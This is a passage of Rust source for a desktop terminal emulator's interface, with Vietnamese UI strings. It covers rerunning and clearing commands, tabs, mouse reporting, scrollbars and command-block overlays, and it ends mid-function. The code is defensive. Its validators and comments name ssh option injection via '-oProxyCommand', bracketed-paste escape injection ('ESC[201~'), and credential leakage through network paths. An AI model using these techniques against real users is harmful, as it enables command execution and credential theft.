/// "Run again": types the command and presses Enter, but only for text the shell's hook sent.
/// Text read off the screen is typed in one line and left for the user to check and run.
fn rerun(ctx: &egui::Context, t: &mut Session, cmd: &str, trusted: bool) {
    scroll_to_bottom(t);
    if rerun_runs(t.profile.id, trusted) {
        t.paste(cmd);
        t.send(b"\r");
    } else {
        t.paste(&snippet_paste_text(cmd));
        crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::t("Đã gõ lại lệnh — nhấn Enter để chạy"));
    }
}

/// What the pane's right-click menu asks for.
enum PaneMenu {
    Copy,
    Paste,
    SelectAll,
    CopyLast,
    Find,
    Clear,
    Split(bool),
    Export,
    Snippets,
    Broadcast,
}

/// The last command that finished: its block index.
fn last_output_block(cb: &Cb) -> Option<usize> {
    cb.blocks.iter().rposition(|b| b.start.is_some() && b.end.is_some())
}

/// Copies the output of the last finished command, with a toast either way.
fn copy_last_output(ctx: &egui::Context, t: &Session) {
    let last = last_output_block(t.parser.lock().unwrap().callbacks());
    match last {
        Some(i) => {
            let text = block_output(t, i);
            let n = text.lines().count();
            ctx.copy_text(text);
            crate::kit::toast(ctx, crate::kit::Kind::Ok, crate::i18n::tf(format!("Đã sao chép {n} dòng output")));
        }
        None => crate::kit::toast(ctx, crate::kit::Kind::Info, crate::i18n::t("Chưa có lệnh nào chạy xong")),
    }
}

/// Clears the screen, the scrollback and the blocks. Never types a command line: whatever is
/// half-typed at the prompt, or a running program (a REPL, vim), would get it as input. Only
/// at an empty, idle prompt is the shell asked for a fresh one, with Ctrl+L.
fn clear_tab(ctx: &egui::Context, t: &mut Session) {
    let is_cmd = t.profile.id == "cmd";
    let (cleared, reply) = {
        let mut g = t.parser.lock().unwrap();
        let reply = clear_reply(&g, is_cmd);
        (clear_local(&mut g), reply)
    };
    if !cleared {
        crate::kit::toast(ctx, crate::kit::Kind::Info, crate::i18n::t("Không xoá được khi một chương trình toàn màn hình đang mở"));
        return;
    }
    // Its text is gone.
    t.sel = None;
    if let Some(b) = reply {
        t.send(b);
    }
}

/// What Clear sends to the shell: Ctrl+L, and only when shell integration says the shell sits
/// at an empty prompt (no command running, nothing typed). cmd ignores Ctrl+L: nothing.
fn clear_reply(p: &vt100::Parser<Cb>, is_cmd: bool) -> Option<&'static [u8]> {
    (!is_cmd && idle_empty_prompt(p.callbacks(), p.screen())).then_some(b"\x0c")
}

/// The shell waits at a prompt (mark A then B, no command since) and the cursor is right
/// where typing starts, with nothing after it on its row.
fn idle_empty_prompt(cb: &Cb, s: &vt100::Screen) -> bool {
    if s.alternate_screen() {
        return false;
    }
    let Some((bl, bc)) = cb.blocks.last().filter(|b| b.start.is_none() && b.end.is_none()).and_then(|b| b.input) else { return false };
    let (row, col) = s.cursor_position();
    if cb.abs_cursor(s) != bl || col != bc {
        return false;
    }
    let cols = s.size().1.get();
    (col..cols).all(|c| s.cell(row, c).is_none_or(|c| c.contents().trim().is_empty()))
}

/// Clears what is ours to clear without the shell: the scrollback, the rows above the cursor
/// and the blocks on them. The cursor's row stays (the prompt or the running program writes
/// there) and the cursor does not move, so the shell's idea of the screen stays right. Lines
/// stay absolute. False, and nothing done, while a full-screen program owns the screen.
fn clear_local(p: &mut vt100::Parser<Cb>) -> bool {
    if p.screen().alternate_screen() {
        return false;
    }
    let (row, col) = p.screen().cursor_position();
    let line = p.callbacks().abs_cursor(p.screen());
    let mut erase = String::new();
    for r in 0..row {
        erase.push_str(&format!("\x1b[{};1H\x1b[2K", r + 1));
    }
    if !erase.is_empty() {
        erase.push_str(&format!("\x1b[{};{}H", row + 1, col + 1));
        p.process(erase.as_bytes());
    }
    let n = p.screen().scrollback_len();
    p.callbacks_mut().dropped += n;
    p.screen_mut().clear_scrollback();
    let cb = p.callbacks_mut();
    // Only an open block (a prompt, a running command) is still in use; it now starts on the
    // cursor's row. Typing that began on an erased row can no longer be read off the screen.
    let open = cb.blocks.pop().filter(|b| b.end.is_none());
    cb.blocks.clear();
    if let Some(mut b) = open {
        b.prompt = b.prompt.max(line);
        if let Some(s) = b.start.as_mut() {
            s.0 = s.0.max(line);
        }
        if b.input.is_some_and(|(l, _)| l < line) {
            b.input = None;
        }
        cb.blocks.push(b);
    }
    true
}

/// The font size after Ctrl+= (1), Ctrl+- (-1) or Ctrl+0 (0, back to the default).
fn font_step(cur: f32, step: i32) -> f32 {
    if step == 0 { DEFAULT_FONT } else { (cur + step as f32).clamp(9.0, 28.0) }
}

/// A tab name as typed: trimmed, at most 40 chars, None (the shell's title again) when empty.
fn tab_name(text: &str) -> Option<String> {
    let t: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    let t: String = t.chars().take(40).collect();
    (!t.is_empty()).then_some(t)
}

/// Room for one tab's title (px) when `n` tabs share `width` of the strip: the new-tab buttons
/// and each tab's icon, close button and gap taken off; at most a long title, never less than a
/// few chars.
fn tab_title_room(width: f32, n: usize) -> f32 {
    let per = (width - 80.0) / n.max(1) as f32 - 66.0;
    if per.is_nan() { 200.0 } else { per.clamp(36.0, 200.0) }
}

/// What Shift+Enter does where the console host reads key records, and where no tab has shown that
/// it does: there it runs the command in PowerShell (see enter_for_host).
const NEW_LINE: &str = "Xuống dòng, không chạy (PowerShell, AI)";
const NEW_LINE_AI: &str = "Xuống dòng, không chạy (AI; PowerShell chỉ khi Windows hỗ trợ)";

/// The keys and mouse presses the shortcut list shows, and what each does.
const KEYS: &[(&str, &str)] = &[
    ("Ctrl+Shift+T", "Tab mới"),
    ("Ctrl+Shift+W", "Đóng tab"),
    ("Ctrl+Tab · Ctrl+Shift+Tab", "Tab kế · tab trước"),
    ("Ctrl+Alt+1…8 · 9", "Tới tab đó · tab cuối"),
    ("Alt+Shift+D", "Chia màn hình"),
    ("Alt+← → ↑ ↓", "Sang khung kia khi chia"),
    ("Ctrl+Shift+F", "Tìm trong output"),
    ("Ctrl+Shift+P", "Đoạn lệnh đã lưu"),
    ("Ctrl+Shift+↑ · ↓", "Lệnh trước · lệnh sau"),
    ("Ctrl+Shift+A", "Chọn tất cả"),
    ("Shift+Enter", NEW_LINE),
    ("Ctrl+= · Ctrl+- · Ctrl+0", "Chữ to hơn · nhỏ hơn · mặc định"),
];
const MOUSE_KEYS: &[(&str, &str)] = &[
    ("Ctrl+bấm", "Mở link hoặc file"),
    ("Nhấp đúp · nhấp ba lần", "Chọn từ · chọn dòng"),
    ("Shift+bấm", "Nối dài vùng chọn"),
    ("Ctrl+lăn chuột", "Đổi cỡ chữ"),
    ("Kéo tab · nhấp đúp tab", "Đổi thứ tự · đổi tên"),
];

/// The shortcut list of the tab strip's keyboard chip: keys on the left, what they do beside them.
/// `key_records`: the console host reads them, so Shift+Enter works in PowerShell too.
fn keys_ui(ui: &mut egui::Ui, p: &Palette, key_records: bool) {
    ui.set_max_width(460.0);
    for (k, (title, rows)) in [("Phím tắt", KEYS), ("Chuột", MOUSE_KEYS)].into_iter().enumerate() {
        if k > 0 {
            ui.add_space(8.0);
        }
        ui.label(RichText::new(crate::i18n::t(title)).size(11.5).family(crate::theme::semibold()).color(p.fg2));
        egui::Grid::new(("term-keys", k)).num_columns(2).min_col_width(168.0).min_row_height(20.0).spacing([14.0, 2.0]).show(ui, |ui| {
            for &(key, what) in rows {
                let what = if what == NEW_LINE && !key_records { NEW_LINE_AI } else { what };
                ui.label(RichText::new(crate::i18n::t(key)).size(12.5).family(crate::theme::semibold()).color(p.fg));
                ui.label(RichText::new(crate::i18n::t(what)).size(12.5).color(p.fg));
                ui.end_row();
            }
        });
    }
}

/// Where a tab dragged with the pointer at `x` goes: 1 or -1 place, 0 when it stays. `tabs` are the
/// tabs' (left, right) edges, `i` the dragged one. It changes places only once the pointer is out
/// of it and would be over it again after the move, so tabs of different widths never flicker.
fn drag_step(tabs: &[(f32, f32)], i: usize, x: f32) -> i32 {
    let Some(&(l, r)) = tabs.get(i) else { return 0 };
    if tabs.get(i + 1).is_some_and(|n| x > r.max(n.1 - (r - l))) {
        1
    } else if i > 0 && x < l.min(tabs[i - 1].0 + (r - l)) {
        -1
    } else {
        0
    }
}

/// The chips at the right of the tab strip when none is folded away (keys, colours, split,
/// snippets, clear, find, history: 30 px and a gap each), plus room for the AI chip.
const FULL_CHIPS_W: f32 = 7.0 * 34.0 + 44.0;

/// Whether the agent pills (`pills` px) fit in the `left` px of the tab strip that the buttons at
/// its right leave, beside `tabs` tabs at their narrowest (a short title, icon, close button)
/// and `popped` chips of tabs in their own window, plus the new-tab buttons.
fn agents_fit(left: f32, tabs: usize, popped: usize, pills: f32) -> bool {
    let tabs_min = tabs as f32 * 98.0 + popped as f32 * 110.0 + 72.0;
    left - tabs_min - pills >= 0.0
}

/// `%SystemRoot%\explorer.exe` as a full path (never looked up on PATH).
fn explorer_exe() -> PathBuf {
    let root = std::env::var_os("SystemRoot").map(PathBuf::from).filter(|r| r.is_absolute()).unwrap_or_else(|| PathBuf::from(r"C:\Windows"));
    root.join("explorer.exe")
}

/// Shows folder `dir` in Explorer (a local folder only: a network path is never touched).
fn open_in_explorer(ctx: &egui::Context, dir: &Path) {
    let ok = dir.is_absolute() && !is_remote(&dir.to_string_lossy()) && dir.is_dir();
    if !ok || std::process::Command::new(explorer_exe()).arg(dir).spawn().is_err() {
        crate::kit::toast(ctx, crate::kit::Kind::Error, crate::i18n::t("Không mở được thư mục trong Explorer"));
    }
}

/// Mouse buttons as a program that asked for the mouse (xterm modes) gets them.
const MOUSE_LEFT: u8 = 0;
const MOUSE_MIDDLE: u8 = 1;
const WHEEL_UP: u8 = 64;
const WHEEL_DOWN: u8 = 65;
/// Added to the button while it moves held down.
const MOUSE_MOTION: u8 = 32;

/// A mouse event for a program that asked for them (vim with `mouse=a`, htop, lazygit, fzf):
/// `button` (MOUSE_LEFT, WHEEL_UP…, + MOUSE_MOTION for a drag) at 0-based cell (`row`, `col`),
/// pressed or let go, with Alt / Ctrl. None when the encoding cannot carry the cell (the old one
/// stops at column 223).
fn mouse_report(enc: vt100::MouseProtocolEncoding, button: u8, alt: bool, ctrl: bool, row: u16, col: u16, press: bool) -> Option<Vec<u8>> {
    let mods = 8 * u32::from(alt) + 16 * u32::from(ctrl);
    let b = button as u32 | mods;
    let (x, y) = (col as u32 + 1, row as u32 + 1);
    if enc == vt100::MouseProtocolEncoding::Sgr {
        return Some(format!("\x1b[<{b};{x};{y}{}", if press { 'M' } else { 'm' }).into_bytes());
    }
    // The old encodings know no button on release: "3", with the modifiers.
    let code = if press { b } else { 3 | mods };
    let mut out = b"\x1b[M".to_vec();
    for v in [code + 32, x + 32, y + 32] {
        if enc == vt100::MouseProtocolEncoding::Utf8 {
            let c = char::from_u32(v).filter(|_| v < 2048)?;
            out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes());
        } else {
            out.push(u8::try_from(v).ok()?);
        }
    }
    Some(out)
}

/// What a paste sends: line breaks (the ones paste_preview shows) as Enter (CR), tabs, and no
/// other control character: copied text can hide an ESC that ends a bracketed paste early
/// ("ESC[201~") and runs the rest as typed keys, or a Ctrl+C / Ctrl+D that acts at once.
fn paste_payload(text: &str, bracketed: bool) -> Vec<u8> {
    let text = text.replace("\r\n", "\r").replace(['\n', '\u{85}', '\u{2028}', '\u{2029}'], "\r");
    let text: String = text.chars().filter(|c| !c.is_control() || matches!(c, '\r' | '\t')).collect();
    if !bracketed {
        return text.into_bytes();
    }
    let mut out = b"\x1b[200~".to_vec();
    out.extend_from_slice(text.as_bytes());
    out.extend_from_slice(b"\x1b[201~");
    out
}

/// Whether closing a tab asks first: a command is running in it, or it is a live SSH or AI
/// session (closing ends the remote session or the agent's work).
fn close_needs_confirm(profile_id: &str, done: bool, running: bool) -> bool {
    !done && (running || matches!(profile_id, "ssh" | "agent"))
}

/// The active tab after closing the tabs `closed` (ids) out of `ids` (in order): the same tab
/// when it stays open, else the one that took its place (the last one at the end).
fn active_after_close(ids: &[u64], active: usize, closed: &[u64]) -> usize {
    let left: Vec<u64> = ids.iter().copied().filter(|i| !closed.contains(i)).collect();
    if left.is_empty() {
        return 0;
    }
    if let Some(pos) = ids.get(active).and_then(|a| left.iter().position(|x| x == a)) {
        return pos;
    }
    // The tabs before the active one that are still open: the next open tab sits right there.
    let before = ids.iter().take(active).filter(|i| !closed.contains(i)).count();
    before.min(left.len() - 1)
}

/// The tab Ctrl+Alt+`digit` goes to among `len` tabs: 1…8 that one (if there is one), 9 the
/// last.
fn tab_for_digit(digit: usize, len: usize) -> Option<usize> {
    match digit {
        9 => len.checked_sub(1),
        1..=8 => (digit <= len).then(|| digit - 1),
        _ => None,
    }
}

/// Ctrl+wheel (or a touchpad pinch) over a pane: from the zoom gathered so far (`acc`, the log of
/// the factor) and this frame's `factor`, the new sum and a font step (1 bigger, -1 smaller, 0
/// none). A wheel notch (egui spreads its factor of about 1.28 over a few frames) is one step;
/// a frame with no zoom ends the gesture and drops what is left.
fn wheel_zoom(acc: f32, factor: f32) -> (f32, i32) {
    if !factor.is_finite() || factor <= 0.0 || (factor - 1.0).abs() < 1e-4 {
        return (0.0, 0);
    }
    let acc = acc + factor.ln();
    if acc >= 0.2 {
        (0.0, 1)
    } else if acc <= -0.2 {
        (0.0, -1)
    } else {
        (acc, 0)
    }
}

/// The wheel over a pane: from the px gathered so far (`acc`) and this frame's `dy`, what is left
/// over and the whole lines of `rh` px to scroll. egui spreads a notch over frames of a few px and
/// a touchpad sends 1 px at a time: rounded frame by frame, slow scrolling went nowhere.
fn wheel_lines(acc: f32, dy: f32, rh: f32) -> (f32, i32) {
    if !dy.is_finite() || rh.is_nan() || rh <= 0.0 {
        return (0.0, 0);
    }
    // Turned round: what was left over the other way is dropped.
    let sum = if acc * dy < 0.0 { dy } else { acc + dy };
    let lines = (sum / rh).trunc();
    (sum - lines * rh, lines as i32)
}

/// Where a split between `lo` and `hi` is divided for the first pane's share `ratio`: each pane
/// keeps 120 px, or half when there is not room for two of those.
fn split_at(lo: f32, hi: f32, ratio: f32) -> f32 {
    let len = (hi - lo).max(0.0);
    let min = (len / 2.0).min(120.0);
    lo + (ratio * len).max(min).min(len - min)
}

/// Selection `sel` with its nearer end moved to `to` (Shift+click): it always starts at the end
/// that stays, so a drag goes on from there.
fn extend_sel(sel: ((usize, u16), (usize, u16)), to: (usize, u16)) -> ((usize, u16), (usize, u16)) {
    let (a, b) = if sel.0 <= sel.1 { sel } else { (sel.1, sel.0) };
    if to < a { (b, to) } else { (a, to) }
}

/// The scrollbar's thumb on a track `track` px long, for `rows` rows in view, `back` lines of
/// scrollback and the view `off` lines up: (top, height), never under 24 px high.
fn bar_thumb(track: f32, rows: usize, back: usize, off: usize) -> (f32, f32) {
    let h = (track * rows as f32 / (rows + back).max(1) as f32).max(24.0).min(track);
    let up = if back == 0 { 0.0 } else { off.min(back) as f32 / back as f32 };
    ((track - h) * (1.0 - up), h)
}

/// How many lines up the view is with a thumb `h` px high at `y` (the reverse of bar_thumb).
fn bar_offset(track: f32, h: f32, back: usize, y: f32) -> usize {
    let room = track - h;
    if room <= 0.0 {
        return 0;
    }
    (back as f32 * (1.0 - (y / room).clamp(0.0, 1.0))).round() as usize
}

/// The scrollbar in the pane's right margin, with a tick for each failed command (red) and each
/// line found (amber). Returns where a press or drag wants the view (lines up).
#[allow(clippy::too_many_arguments)]
fn scroll_bar(ui: &egui::Ui, p: &Palette, rect: egui::Rect, s: &vt100::Screen, cb: &Cb, find: Option<&Find>, id: u64, grab: &mut Option<(u64, f32)>) -> Option<usize> {
    let (rows, back) = (s.size().0.get() as usize, s.scrollback_len());
    let lane = egui::Rect::from_min_max(egui::pos2(rect.right() - 10.0, rect.top() + 3.0), rect.max - egui::vec2(0.0, 3.0));
    if lane.height() < 40.0 {
        return None;
    }
    let resp = ui.interact(lane, egui::Id::NULL.with(("term-bar", id)), egui::Sense::click_and_drag());
    let (y, h) = bar_thumb(lane.height(), rows, back, s.scrollback());
    let down = resp.is_pointer_button_down_on();
    let mut to = None;
    if down {
        if let Some(at) = ui.input(|i| i.pointer.interact_pos()).map(|q| q.y - lane.top()) {
            // Held where it was pressed; a press beside the thumb brings its middle there.
            let hold = match *grab {
                Some((g, o)) if g == id => o,
                _ => if at >= y && at <= y + h { at - y } else { h / 2.0 },
            };
            *grab = Some((id, hold));
            to = Some(bar_offset(lane.height(), h, back, at - hold));
        }
    } else if grab.is_some_and(|g| g.0 == id) {
        *grab = None;
    }
    let (w, alpha) = if down { (7.0, 0.55) } else if resp.hovered() { (7.0, 0.42) } else { (4.0, 0.22) };
    let x1 = rect.right() - 2.0;
    let thumb = egui::Rect::from_min_max(egui::pos2(x1 - w, lane.top() + y), egui::pos2(x1, lane.top() + y + h));
    let mut last = f32::NAN;
    let mut tick = |line: usize, c: Color32| {
        // One tick for the lines that share a pixel row.
        let ty = (lane.top() + (line as f32 + 0.5) / (rows + back) as f32 * lane.height()).round();
        if ty != last {
            last = ty;
            // Beside the thumb: many matches must not hide where the view is.
            ui.painter().rect_filled(egui::Rect::from_min_max(egui::pos2(x1 - 9.0, ty - 1.0), egui::pos2(x1 - 5.0, ty + 1.0)), 0.0, c);
        }
    };
    if let Some(f) = find {
        f.hits.iter().filter_map(|l| (l + f.base).checked_sub(cb.dropped)).for_each(|l| tick(l, WARN_AMBER));
    }
    cb.blocks.iter().filter(|b| b.exit.is_some_and(|c| c != 0)).filter_map(|b| b.prompt.checked_sub(cb.dropped)).for_each(|l| tick(l, FAIL_RED));
    ui.painter().rect_filled(thumb, w / 2.0, p.fg.gamma_multiply(alpha));
    to
}

/// The width of a form's fields in a dialog `w` px wide: what its widest label (these texts,
/// translated here) and the 10 px between the columns leave.
fn fields_width(ui: &egui::Ui, w: f32, labels: &[&'static str]) -> f32 {
    let font = egui::TextStyle::Body.resolve(ui.style());
    let label = labels.iter().map(|l| ui.fonts_mut(|f| f.layout_no_wrap(crate::i18n::t(*l).to_string(), font.clone(), Color32::WHITE).size().x)).fold(ui.spacing().interact_size.x, f32::max);
    (w - label.ceil() - 10.0).max(120.0)
}

/// The tab index after Ctrl+Tab (`step` 1) or Ctrl+Shift+Tab (-1), wrapping around.
fn cycle_tab(active: usize, len: usize, step: i32) -> usize {
    if len == 0 {
        return 0;
    }
    (active as i64 + step as i64).rem_euclid(len as i64) as usize
}

/// What is wrong with an SSH target (user@host), if anything. A leading "-" would be read by
/// ssh as an option (-oProxyCommand=… runs a local program), a space as a second argument.
fn ssh_target_problem(target: &str) -> Option<&'static str> {
    let t = target.trim();
    if t.starts_with('-') {
        Some("Máy không được bắt đầu bằng dấu -")
    } else if t.chars().any(char::is_whitespace) {
        Some("Máy không được chứa dấu cách")
    } else {
        None
    }
}

/// A network path (\\host\… or //host/…) that is not a WSL distro's. Program output can name
/// one (as the folder, or as a link): looking at it waits on the network and sends the user's
/// Windows credentials to that host, so it is never touched.
fn is_remote(path: &str) -> bool {
    let p = path.replace('/', "\\").to_ascii_lowercase();
    p.starts_with("\\\\") && !p.starts_with("\\\\wsl.localhost\\") && !p.starts_with("\\\\wsl$\\")
}

/// Visible row `r` as text with the cell column of each char and, last, the column after the
/// row: a wide glyph (emoji, CJK) takes two cells and a cell can hold several chars.
fn row_cells(s: &vt100::Screen, r: u16) -> (String, Vec<u16>) {
    let cols = s.size().1.get();
    let (mut text, mut at) = (String::new(), vec![]);
    for c in 0..cols {
        let Some(cell) = s.cell(r, c) else { break };
        if cell.is_wide_continuation() {
            continue;
        }
        let t = cell.contents();
        if t.is_empty() {
            text.push(' ');
            at.push(c);
        }
        for ch in t.chars() {
            text.push(ch);
            at.push(c);
        }
    }
    at.push(cols);
    (text, at)
}

/// How many rows above and below the pointer a wrapped line is followed for a link.
const LINK_ROWS: u16 = 40;

/// The wrapped line that visible row `r` is part of, as text with the cell of each char, and
/// whether it goes on below the last row read (out of view, or longer than LINK_ROWS).
fn wrapped_cells(s: &vt100::Screen, r: u16) -> (String, Vec<(u16, u16)>, bool) {
    let rows = s.size().0.get();
    let (mut a, mut b) = (r, r);
    while a > 0 && r - a < LINK_ROWS && s.row_wrapped(a - 1) {
        a -= 1;
    }
    while b + 1 < rows && b - r < LINK_ROWS && s.row_wrapped(b) {
        b += 1;
    }
    let (mut text, mut at) = (String::new(), vec![]);
    for row in a..=b {
        let (t, mut cells) = row_cells(s, row);
        cells.pop();
        text.push_str(&t);
        at.extend(cells.into_iter().map(|c| (row, c)));
    }
    (text, at, s.row_wrapped(b))
}

/// The link under cell (`r`, `c`) of the visible screen, also one that wrapped over several rows:
/// its part on each row as (row, first column, end column), in cells, and the link.
fn link_at_cell(s: &vt100::Screen, r: u16, c: u16, cwd: &Path, wsl: Option<&str>) -> Option<(Vec<(u16, u16, u16)>, Link)> {
    let (text, at, more) = wrapped_cells(s, r);
    // The char at the cell, or the wide glyph whose second half it is.
    let i = at.partition_point(|x| *x <= (r, c)).checked_sub(1)?;
    let (a, b, link) = link_at(&text, i, cwd, wsl)?;
    // It goes on where it cannot be read: no link rather than a wrong one.
    if more && !text.chars().skip(b).any(char::is_whitespace) {
        return None;
    }
    let mut parts: Vec<(u16, u16, u16)> = vec![];
    for &(row, col) in &at[a..b] {
        let end = col + if s.cell(row, col).is_some_and(vt100::Cell::is_wide) { 2 } else { 1 };
        match parts.last_mut().filter(|x| x.0 == row) {
            Some(x) => x.2 = end,
            None => parts.push((row, col, end)),
        }
    }
    Some((parts, link))
}

/// What a click on a command block asks for.
enum BlockAct {
    CopyCmd(String),
    CopyOut(usize),
    /// The command and whether its text came in a mark (else it is only typed in, not run).
    Rerun(String, bool),
    /// Opens the snippet form with the command; nothing is saved before the user says so (a command
    /// can hold a password).
    Save(String),
    Show(usize),
}

const OK_GREEN: Color32 = Color32::from_rgb(0x2e, 0xa0, 0x43);
/// Failed-command marks: the one red of the app.
const FAIL_RED: Color32 = crate::kit::RED;

/// The toast for a long command that finished: "<command> — done (<time>)".
/// `flash`: when no window of DevSuite has the focus, its taskbar button flashes too.
fn toast_note(ctx: &egui::Context, cmd: String, ok: bool, d: std::time::Duration, flash: bool) {
    if flash && !ctx.input(|i| i.focused || i.raw.viewports.values().any(|v| v.focused == Some(true))) {
        ctx.send_viewport_cmd(egui::ViewportCommand::RequestUserAttention(egui::UserAttentionType::Informational));
    }
    let cmd: String = if cmd.chars().count() > 40 { cmd.chars().take(39).chain(['…']).collect() } else { cmd };
    let kind = if ok { crate::kit::Kind::Ok } else { crate::kit::Kind::Error };
    let what = if ok { crate::i18n::t("xong") } else { crate::i18n::t("lỗi") };
    crate::kit::toast(ctx, kind, format!("{cmd} — {what} ({})", fmt_took(d)));
}

fn fmt_took(d: std::time::Duration) -> String {
    let s = d.as_secs_f32();
    if s < 1.0 {
        format!("{} ms", d.as_millis())
    } else if s < 60.0 {
        format!("{s:.1} s")
    } else if d.as_secs() < 3600 {
        format!("{}m {:02}s", d.as_secs() / 60, d.as_secs() % 60)
    } else {
        // A dev server or ssh session runs for hours: "125m 07s" reads badly.
        format!("{}h {:02}m", d.as_secs() / 3600, d.as_secs() % 3600 / 60)
    }
}

fn block_color(b: &Block, p: &Palette) -> Color32 {
    match (b.end, b.exit) {
        (None, _) => p.accent,
        (Some(_), Some(0)) => OK_GREEN,
        (Some(_), Some(_)) => FAIL_RED,
        (Some(_), None) => p.fg3,
    }
}

/// Command blocks over the grid: a coloured bar beside each command (running, ok, failed),
/// a thin rule between commands, and on hover the command's time with copy / save / rerun buttons.
/// `can_save`: the snippet form can open (it belongs to the main window, not to a popped-out tab).
#[allow(clippy::too_many_arguments)]
fn blocks_overlay(ui: &egui::Ui, p: &Palette, s: &vt100::Screen, cb: &Cb, area: egui::Rect, cw: f32, rh: f32, id: u64, can_save: bool) -> Option<BlockAct> {
    let rows = s.size().0.get() as isize;
    let top = cb.top(s) as isize;
    let cursor = cb.abs_cursor(s) as isize;
    let outer = area.expand2(egui::vec2(14.0, 10.0));
    let hover = ui.input(|i| i.pointer.hover_pos()).filter(|h| outer.contains(*h));
    let painter = ui.painter_at(outer);
    let now = ui.input(|i| i.time);
    let mut act = None;
    let mut animate = false;
    // When a running command's timer must be drawn again (see run_tick).
    let mut tick: Option<std::time::Duration> = None;
    let focused = ui.input(|i| i.focused);
    // Test switch DEVSUITE_NATIVE_TERM_HOVER: the last finished block drawn as hovered.
    let force_hover = std::env::var_os("DEVSUITE_NATIVE_TERM_HOVER").is_some();
    let last_done = cb.blocks.iter().rposition(|b| b.end.is_some() && b.start.is_some());
    for (i, b) in cb.blocks.iter().enumerate() {
        if b.start.is_none() {
            continue;
        }
        let r0 = b.prompt as isize - top;
        let r1 = match b.end {
            Some((l, c)) => l as isize - top + isize::from(c > 0),
            None => cursor - top + 1,
        };
        if r1 <= 0 || r0 >= rows || r1 <= r0 {
            continue;
        }
        let (v0, v1) = (r0.max(0), r1.min(rows));
        let (y0, y1) = (area.top() + v0 as f32 * rh, area.top() + v1 as f32 * rh);
        let mut col = block_color(b, p);
        if b.running() && pulses(b.start.map(|(_, t)| t.elapsed()).unwrap_or_default(), focused) {
            animate = true;
            col = col.gamma_multiply(0.55 + 0.45 * ((now * 4.0).sin() as f32 * 0.5 + 0.5));
        }
        if r0 > 0 {
            painter.hline(outer.left() + 4.0..=outer.right() - 4.0, y0 - 0.5, egui::Stroke::new(1.0, p.border.gamma_multiply(0.8)));
        }
        let forced = force_hover && Some(i) == last_done;
        let hovered = forced || hover.is_some_and(|h| h.y >= y0 && h.y < y1);
        if hovered {
            painter.rect_filled(egui::Rect::from_min_max(egui::pos2(outer.left(), y0), egui::pos2(outer.right(), y1)), 0.0, if p.dark { Color32::from_white_alpha(6) } else { Color32::from_black_alpha(8) });
        }
        painter.rect_filled(egui::Rect::from_min_max(egui::pos2(area.left() - 9.0, y0 + 2.0), egui::pos2(area.left() - (if hovered { 5.0 } else { 6.5 }), y1 - 2.0)), 1.5, col);
        // Status pill at the right of the block's first row.
        let failed = b.exit.is_some_and(|c| c != 0);
        let long_run = b.start.is_some_and(|(_, t)| t.elapsed().as_secs() >= 2) && b.running();
        if !(hovered || failed || long_run) {
            continue;
        }
        // A quiet command (sleep, a silent build step) prints nothing that would repaint: its
        // timer ticks on its own while the window has focus, never faster than it can change.
        if b.running() && focused {
            let next = run_tick(b.start.map(|(_, t)| t.elapsed()).unwrap_or_default());
            tick = Some(tick.map_or(next, |d: std::time::Duration| d.min(next)));
        }
        let status = match (b.end, b.exit) {
            (None, _) => format!("⏵ {}", fmt_took(b.start.map(|(_, t)| t.elapsed()).unwrap_or_default())),
            (Some(_), Some(0)) => format!("✓ {}", b.took.map(fmt_took).unwrap_or_default()),
            (Some(_), Some(c)) => format!("✗ {c} · {}", b.took.map(fmt_took).unwrap_or_default()),
            (Some(_), None) => b.took.map(fmt_took).unwrap_or_default(),
        };
        let galley = painter.layout_no_wrap(status, egui::FontId::proportional(11.5), col);
        let mut btns: Vec<(&str, &str)> = vec![];
        if hovered {
            btns.extend([("copy", "Sao chép lệnh"), ("file", "Sao chép output")]);
            if can_save && !b.cmd.trim().is_empty() {
                btns.push(("save", "Lưu thành đoạn lệnh…"));
            }
            if b.end.is_some() {
                btns.push(("refresh", "Chạy lại"));
            }
        }
        let bw = 22.0;
        // On hover the command itself, so what "copy" and "run again" will use is in view; in a
        // narrow pane only as many chars as fit beside the status and the buttons (none if few).
        let fixed = galley.size().x + 16.0 + btns.len() as f32 * bw + if btns.is_empty() { 0.0 } else { 6.0 };
        let char_w = painter.layout_no_wrap("M".into(), egui::FontId::monospace(11.5), p.fg2).size().x;
        let max_chars = if hovered { pill_cmd_chars(outer.width() - 20.0 - fixed - 10.0, char_w) } else { 0 };
        let shown: String = if max_chars > 0 { b.cmd.replace('\n', " ") } else { String::new() };
        let shown: String = if shown.chars().count() > max_chars { shown.chars().take(max_chars.saturating_sub(1)).chain(['…']).collect() } else { shown };
        let cmd_galley = painter.layout_no_wrap(shown, egui::FontId::monospace(11.5), p.fg2);
        let cmd_w = if max_chars > 0 { cmd_galley.size().x + 10.0 } else { 0.0 };
        let w = cmd_w + galley.size().x + 16.0 + btns.len() as f32 * bw + if btns.is_empty() { 0.0 } else { 6.0 };
        let h = (rh - 1.0).max(16.0);
        let ytop = if r0 >= 0 { y0 + 0.5 } else { area.top() + 0.5 };
        let pill = egui::Rect::from_min_size(egui::pos2(outer.right() - 10.0 - w, ytop), egui::vec2(w, h));
        // Shown all the time (failed, running) it must not hide the command in a narrow pane: the
        // coloured bar still tells, and hovering brings the pill.
        if !hovered && area.left() + row_end(s, v0 as u16) as f32 * cw > pill.left() - 4.0 {
            continue;
        }
        painter.rect(pill, 6.0, p.bg2, egui::Stroke::new(1.0, p.border), egui::StrokeKind::Inside);
        painter.galley(egui::pos2(pill.left() + 8.0, pill.center().y - cmd_galley.size().y / 2.0), cmd_galley, p.fg2);
        painter.galley(egui::pos2(pill.left() + 8.0 + cmd_w, pill.center().y - galley.size().y / 2.0), galley, col);
        let mut x = pill.right() - 3.0 - btns.len() as f32 * bw;
        for (icon, tip) in btns {
            let r = egui::Rect::from_min_size(egui::pos2(x, pill.top() + 1.0), egui::vec2(bw - 2.0, h - 2.0));
            x += bw;
            let resp = ui.interact(r, egui::Id::NULL.with(("term-block", id, i, icon)), egui::Sense::click());
            // "Run again" says exactly what it will run.
            let resp = if icon == "refresh" { resp.on_hover_text(format!("{}\n{}", crate::i18n::t(tip), b.cmd)) } else { resp.on_hover_text(crate::i18n::t(tip)) };
            if resp.hovered() {
                painter.rect_filled(r, 4.0, crate::theme::bg4(p));
            }
            crate::icons::paint(ui, r.shrink(3.0), icon, 13.0, if resp.hovered() { p.fg } else { p.fg2 });
            if resp.clicked() {
                act = Some(match icon {
                    "copy" => BlockAct::CopyCmd(b.cmd.clone()),
                    "file" => BlockAct::CopyOut(i),
